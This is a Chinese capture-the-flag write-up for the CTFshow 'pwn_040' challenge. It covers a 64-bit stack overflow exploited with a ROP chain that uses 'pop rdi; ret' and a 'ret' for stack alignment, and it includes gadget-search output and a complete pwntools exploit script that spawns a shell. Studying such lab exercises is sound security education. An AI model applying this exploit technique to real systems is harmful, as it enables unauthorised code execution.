---
title: "CTFshow PWN 入门 pwn_040（64位栈溢出 ROP：pop rdi + ret 对齐）"
date: "2026-12-06"
category: "Pwn"
platform: "CTFshow"
tags: ["Pwn", "栈溢出", "ROP", "64位", "栈对齐"]
summary: "64 位程序下将 system 与 \"/bin/sh\" 拆开存放；利用 offset = 18 溢出，通过 ret 对齐栈后，用 pop rdi ; ret 将 \".rodata\" 中的 \"/bin/sh\"（0x400808）传入 RDI 并调用 system@plt（0x400520）。"
attachments:
  - file: "files/pwn"
    title: "题目附件 pwn"
    note: "ELF 可执行文件"
  - file: "files/exp.py"
    title: "EXP 脚本"
    note: "pwntools 解题脚本"
---

## 题目信息

- **题目名称**：`pwn_040`
- **题目来源**：CTFshow — PWN — 入门（`03_栈溢出`）
- **题目提示**：`It has system and '/bin/sh', but they don't work together`（`Just easy ret2text&&64bit`）
- **目标**：与 `pwn_039` 类似，程序把 `system` 和 `"/bin/sh"` 拆开存放，但本题为 **64 位架构**，需要用 `pop rdi ; ret` 传递第 1 个参数，并配合 `ret` 完成 16 字节栈对齐后调用 `system("/bin/sh")`。

使用 `checksec pwn` 查看程序架构与保护机制：

![checksec 检查结果](/assets/posts/ctfshow-pwn-040/checksec.jpg)

- `Arch: amd64-64-little`：64 位小端序 ELF 可执行文件（前 6 个整型/指针参数依次通过 `RDI`、`RSI`、`RDX`、`RCX`、`R8`、`R9` 传递）。
- `Stack: No canary found`：未开启 Canary 栈保护。
- `NX: NX enabled`：栈不可执行，需使用 ROP 链复用程序已有指令与数据。
- `PIE: No PIE (0x400000)`：未开启地址随机化，代码段、PLT 与 `.rodata` 地址固定。
- `Stripped: No`：保留符号表。

## 解题步骤

### 1. 确定偏移、函数与字符串地址

结合二进制分析得到关键参数：

- **溢出偏移**：`offset = 18`（10 字节局部缓冲区 + 8 字节 Saved RBP）；
- **`system@plt` 地址**：`0x400520`；
- **`.rodata` 中 `"/bin/sh"` 字符串数据地址**：`0x400808`（与 `pwn_039` 同理，传入的是 `.rodata` 里字符串的数据地址，而不是函数指令地址）。

### 2. 查找 ROP Gadgets（`pop rdi ; ret` 与 `ret`）

在 64 位 Linux（System V ABI）中，`system(const char *command)` 的第 1 个参数需要放在 **`RDI` 寄存器**里，而不是像 32 位那样直接放在栈上，因此需要寻找 `pop rdi ; ret`：

![ROPgadget 查找 pop rdi ; ret](/assets/posts/ctfshow-pwn-040/ropgadget-rdi.png)

```text
ROPgadget --binary ./pwn --only 'pop|ret' | grep 'rdi'
0x00000000004007e3 : pop rdi ; ret
```

同时为了满足 64 位下 `system()` 的 **16 字节栈对齐**要求，再找一条单独的 `ret` gadget：

```text
ROPgadget --binary ./pwn | grep 'ret'
0x00000000004004fe : ret
```

### 3. 构造 64 位 ROP 链与栈对齐分析

整条 ROP 链结构为：`p64(ret) + p64(pop_rdi) + p64(binsh) + p64(system)`：

1. 原函数 `ret` 弹出 `0x4004fe`（`ret`）后，`RSP % 16 == 0`；
2. 执行 `0x4004fe` 的 `ret` 弹出 `0x4007e3`（`pop rdi ; ret`），此时 `RSP % 16 == 8`；
3. 执行 `pop rdi` 把栈上的 `0x400808`（`"/bin/sh"`）弹入 `RDI`（`RSP % 16 == 0`），紧接着 `ret` 弹出 `0x400520`（`system@plt`）；
4. 进入 `system()` 时恰好满足 `RSP % 16 == 8`（等价于正常 `call` 指令压入返回地址后的对齐状态），同时 `RDI == 0x400808`，顺利执行 `system("/bin/sh")`。

### 4. EXP 与运行结果

```python
from pwn import *

p = process('./pwn')
offset = 18
ret = 0x00000000004004fe
binsh = 0x0400808
system = 0x0400520
pop_rdi = 0x00000000004007e3
payload = b'a' * 18 + p64(ret) + p64(pop_rdi) + p64(binsh) + p64(system)
p.sendline(payload)
p.interactive()
```

本地运行 `python3 exp.py` 成功拿到交互式 shell 并执行 `ls`：

![本地运行 exp.py 成功拿到 shell](/assets/posts/ctfshow-pwn-040/exp-run.png)

## 复盘

- **`pwn_039`（32 位）vs `pwn_040`（64 位）**：
  - 32 位通过栈传参：`p32(system) + p32(ret_addr) + p32(binsh)`；
  - 64 位通过寄存器传参：需要 `pop rdi ; ret` 把参数送入 `RDI`，并且调用 `system()` 时通常要在前面加一个 `ret`（`0x4004fe`）保证 16 字节栈对齐。
